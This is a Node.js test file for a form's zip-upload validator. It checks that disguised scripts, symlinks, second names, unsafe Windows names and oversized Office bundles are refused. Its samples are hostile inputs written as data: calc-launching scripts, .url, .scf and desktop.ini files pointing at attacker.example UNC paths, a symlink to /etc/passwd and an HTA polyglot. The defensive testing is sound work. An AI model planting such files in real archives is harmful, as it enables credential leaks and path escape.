// A zip in a form's file field is a folder someone will unpack and open file by file (src/forms/zip.mjs): each file's
// name must say what its bytes are, no entry may carry a second name, be a link or use a file's name as a folder, a zip
// holds only kinds the form takes, and the Office files in one zip share one budget of work. Every sample is made here.
import assert from 'node:assert/strict';
import { describe, test } from 'node:test';
import { FILE_TYPES, sniffFile as sniffAny } from '../src/forms/files.mjs';
import { ZIP_LIMITS } from '../src/forms/zip.mjs';
import { SAMPLES, makeCompound, makeDoc, makeZip, record } from './forms-files-support.mjs';

// (the readers are not reachable from a form yet, forms/files.mjs PLANNED_KINDS: these tests open them directly, by
// naming every kind, the archive and old Office kinds too)
const sniffFile = (b, o = {}) => sniffAny(b, { accept: Object.keys(FILE_TYPES), ...o });

const refused = (zip, pattern, opts) => {
  const r = sniffFile(zip, opts);
  assert.equal(r.type, null, `taken: ${JSON.stringify(r)}`);
  if (pattern) assert.match(r.why, pattern);
  return r;
};
const ok = (zip, opts) => assert.deepEqual(sniffFile(zip, opts), { type: 'zip' });

describe('a file’s name must say what its bytes are', () => {
  test('text, a PDF or a picture under the name of a script, a shortcut, a page or an archive: refused, each', () => {
    const cases = {
      'invoice.js': Buffer.from('WScript.Shell.Run("calc")\n'),
      'run.cmd': Buffer.from('calc.exe\r\n'),
      'open.ps1': Buffer.from('Start-Process calc\n'),
      'macro.vbs': Buffer.from('CreateObject("WScript.Shell").Run "calc"\n'),
      'x.command': Buffer.from('open -a Calculator\n'),
      'link.url': Buffer.from('[InternetShortcut]\r\nURL=file://attacker.example/s/x\r\n'),
      'desktop.scf': Buffer.from('[Shell]\r\nCommand=2\r\nIconFile=\\\\attacker.example\\s\\x.ico\r\n'),
      'desktop.ini': Buffer.from('[.ShellClassInfo]\r\nIconResource=\\\\attacker.example\\s\\x.ico\r\n'),
      'view.html': Buffer.from('GIF89a<script>alert(1)</script>'),
      'app.hta': Buffer.from('%PDF- <hta:application><script>new ActiveXObject("WScript.Shell").Run("calc")</script>'),
      'payload.zip': Buffer.concat([Buffer.from('%PDF- '), makeZip({ 'setup.exe': Buffer.from('MZ\x90\0') })]),
      'notes': Buffer.from('no extension at all\n'),
      'report.pdf.exe': SAMPLES.pdf(),
      'photo.png': SAMPLES.pdf(),
    };
    for (const [name, bytes] of Object.entries(cases)) {
      const r = refused(makeZip({ 'ok.pdf': SAMPLES.pdf(), [name]: bytes }));
      assert.ok(r.why.startsWith(`${name} in it is refused`), `${name}: ${r.why}`);
    }
  });

  test('each kind under its own name is taken, in any case; .jpeg too', () => {
    ok(makeZip({ 'a.PDF': SAMPLES.pdf(), 'b.png': SAMPLES.png(), 'c.jpeg': SAMPLES.jpg(), 'd.JPG': SAMPLES.jpg(), 'e.webp': SAMPLES.webp(), 'f.gif': SAMPLES.gif(), 'g.txt': SAMPLES.txt(), 'h.docx': SAMPLES.docx(), 'i.xlsx': SAMPLES.xlsx(), 'j.pptx': SAMPLES.pptx(), 'k.doc': SAMPLES.doc(), 'l.xls': SAMPLES.xls() }));
  });

  test('an empty file is taken only under the name of a kind the form takes', () => {
    ok(makeZip({ 'empty.txt': Buffer.alloc(0) }));
    refused(makeZip({ 'run.cmd': Buffer.alloc(0) }), /run\.cmd in it is refused/);
  });

  test('names Windows would change or refuse: a colon, a device name, a dot or space at the end of a part', () => {
    for (const name of ['a:b.txt', 'notes.txt:x.exe', 'con.txt', 'NUL', 'aux.pdf', 'com1.txt', 'dir./a.txt', 'dir /a.txt', 'a.txt.', 'a.txt ', 'what?.txt', 'a*.txt', 'a|b.txt']) {
      refused(makeZip({ [name]: Buffer.from('hi') }), /not safe to unpack/);
    }
    ok(makeZip({ 'console.txt': Buffer.from('hi'), 'nullable/a.txt': Buffer.from('hi') }));
  });
});

describe('no second name, no links, no file used as a folder', () => {
  const unicodePath = (name) => Buffer.concat([Buffer.from([1, 0, 0, 0, 0]), Buffer.from(name)]);
  test('the Unicode path or comment field, in the directory or the local header: refused', () => {
    refused(makeZip({ 'notes.txt': { data: Buffer.from('hi'), extra: { 0x7075: unicodePath('notes.bat') } } }), /second name/);
    refused(makeZip({ 'notes.txt': { data: Buffer.from('hi'), localExtra: { 0x7075: unicodePath('notes.bat') } } }), /second name/);
    refused(makeZip({ 'notes.txt': { data: Buffer.from('hi'), extra: { 0x6375: unicodePath('x') } } }), /second name/);
    // other extra fields (a time stamp) are fine
    ok(makeZip({ 'notes.txt': { data: Buffer.from('hi'), extra: { 0x5455: Buffer.alloc(5) }, localExtra: { 0x5455: Buffer.alloc(5) } } }));
    // an extra field that runs past its space is a damaged zip
    const bad = makeZip({ 'notes.txt': { data: Buffer.from('hi'), extra: { 0x5455: Buffer.alloc(5) } } });
    const cd = bad.indexOf(Buffer.from([0x50, 0x4b, 0x01, 0x02]));
    bad.writeUInt16LE(200, cd + 46 + 'notes.txt'.length + 2);
    refused(bad, /damaged/);
  });

  const unix = (mode) => ({ madeBy: (3 << 8) | 20, attrs: (mode << 16) >>> 0 });
  test('a symbolic link (Unix mode or a Windows reparse point), a device, a pipe: refused, whatever it points at', () => {
    refused(makeZip({ docs: { data: Buffer.from('../escaped'), ...unix(0o120777) }, 'docs/notes.txt': Buffer.from('hi') }), /docs in it is a link or a special file/);
    refused(makeZip({ 'a.txt': { data: Buffer.from('/etc/passwd'), ...unix(0o120644) } }), /link or a special file/);
    for (const mode of [0o020644, 0o060644, 0o010644, 0o140644]) refused(makeZip({ 'a.txt': { data: Buffer.from('x'), ...unix(mode) } }), /link or a special file/);
    refused(makeZip({ 'a.txt': { data: Buffer.from('x'), attrs: 0x400 } }), /link or a special file/);
    // a folder that says it is a file, or a file that says it is a folder
    refused(makeZip({ 'd/': { data: Buffer.alloc(0), ...unix(0o100644) } }), /link or a special file/);
    refused(makeZip({ 'a.txt': { data: Buffer.from('x'), ...unix(0o040755) } }), /link or a special file/);
    // plain files and folders with their Unix modes are taken
    ok(makeZip({ 'd/': { data: Buffer.alloc(0), ...unix(0o040755) }, 'd/a.txt': { data: Buffer.from('x'), ...unix(0o100644) } }));
  });

  test('a file whose name is a folder above another entry: refused', () => {
    refused(makeZip({ docs: Buffer.from('hi'), 'docs/notes.txt': Buffer.from('hi') }), /name of a folder/);
    refused(makeZip({ 'Docs.txt': Buffer.from('hi'), 'docs.txt/a.txt': Buffer.from('hi') }), /name of a folder/);
    refused(makeZip({ 'a.txt': Buffer.from('hi'), 'a.txt/': Buffer.alloc(0) }), /same name/);
  });
});

describe('a zip holds only the kinds the form takes', () => {
  const holding = (name, bytes) => makeZip({ 'brief.pdf': SAMPLES.pdf(), [name]: bytes });
  test('a form that takes PDFs and zips: a zip with an old Word or Excel file or a GIF is refused, one of PDFs is taken', () => {
    const accept = ['pdf', 'zip'];
    for (const [name, bytes] of [['old.doc', SAMPLES.doc()], ['old.xls', SAMPLES.xls()], ['pic.gif', SAMPLES.gif()], ['notes.txt', SAMPLES.txt()]]) {
      refused(holding(name, bytes), new RegExp(`${name.replace('.', '\\.')} in it is refused: (its kind is not one this form takes|it is an old Office file, which this form does not take)`), { accept });
    }
    ok(makeZip({ 'a.pdf': SAMPLES.pdf(), 'b/c.pdf': SAMPLES.pdf() }), { accept });
    // with no list the zip may hold every kind Markstage takes
    ok(holding('old.doc', SAMPLES.doc()));
  });
});

describe('the Office files in one zip share one budget', () => {
  // a docx whose relationship parts are large (each up to the 1 MB a part may be), packed small
  const heavyDocx = () => {
    const rel = (i) => `<Relationship Id="r${i}" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://www.example.com/${i}" TargetMode="External"/>`;
    const part = Buffer.from(`<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">${Array.from({ length: 6000 }, (_, i) => rel(i)).join('')}</Relationships>`);
    const files = { '[Content_Types].xml': Buffer.from('<x/>'), 'word/document.xml': Buffer.from('<x/>') };
    for (let i = 0; i < 8; i++) files[`word/_rels/p${i}.xml.rels`] = part;
    return makeZip(files);
  };
  const time = (f) => {
    let best = Infinity;
    for (let i = 0; i < 3; i++) {
      const t = performance.now();
      f();
      best = Math.min(best, performance.now() - t);
    }
    return best;
  };

  test('many copies of one heavy document cost about what one costs (the budget runs out, the zip is refused)', () => {
    const one = heavyDocx();
    assert.deepEqual(sniffFile(one), { type: 'docx' });
    const many = makeZip(Object.fromEntries(Array.from({ length: 40 }, (_, i) => [`copy${i}.docx`, one])));
    assert.ok(many.length < 1024 * 1024, `${many.length} bytes`);
    const r = refused(many, /more than Markstage reads to check a file/);
    assert.match(r.why, /^copy\d+\.docx in it is refused/);
    const base = time(() => sniffFile(one));
    const all = time(() => sniffFile(many));
    // the baseline is measured in this run: a slow machine is slow for both
    assert.ok(all < base * 4 + 250, `40 copies took ${all.toFixed(0)} ms, one took ${base.toFixed(0)} ms`);
  });

  test('at most 50 Office files in one zip', () => {
    const fifty = Object.fromEntries(Array.from({ length: ZIP_LIMITS.office }, (_, i) => [`d${i}.docx`, SAMPLES.docx()]));
    ok(makeZip(fifty));
    refused(makeZip({ ...fifty, 'one-more.xlsx': SAMPLES.xlsx() }), /more than 50 Office files/);
  });

  test('a document sent alone still has its own full budget', () => {
    assert.deepEqual(sniffFile(heavyDocx()), { type: 'docx' });
    assert.deepEqual(sniffFile(heavyDocx()), { type: 'docx' }, 'and the next one again');
  });
});

// (the helpers other files build on are used here too, so a change to them shows up in this file)
test('the old Office helpers still make files the zip takes', () => {
  ok(makeZip({ 'a.doc': makeDoc('x'), 'b.xls': makeCompound([{ name: 'Workbook', data: record(0x000a) }]) }));
});
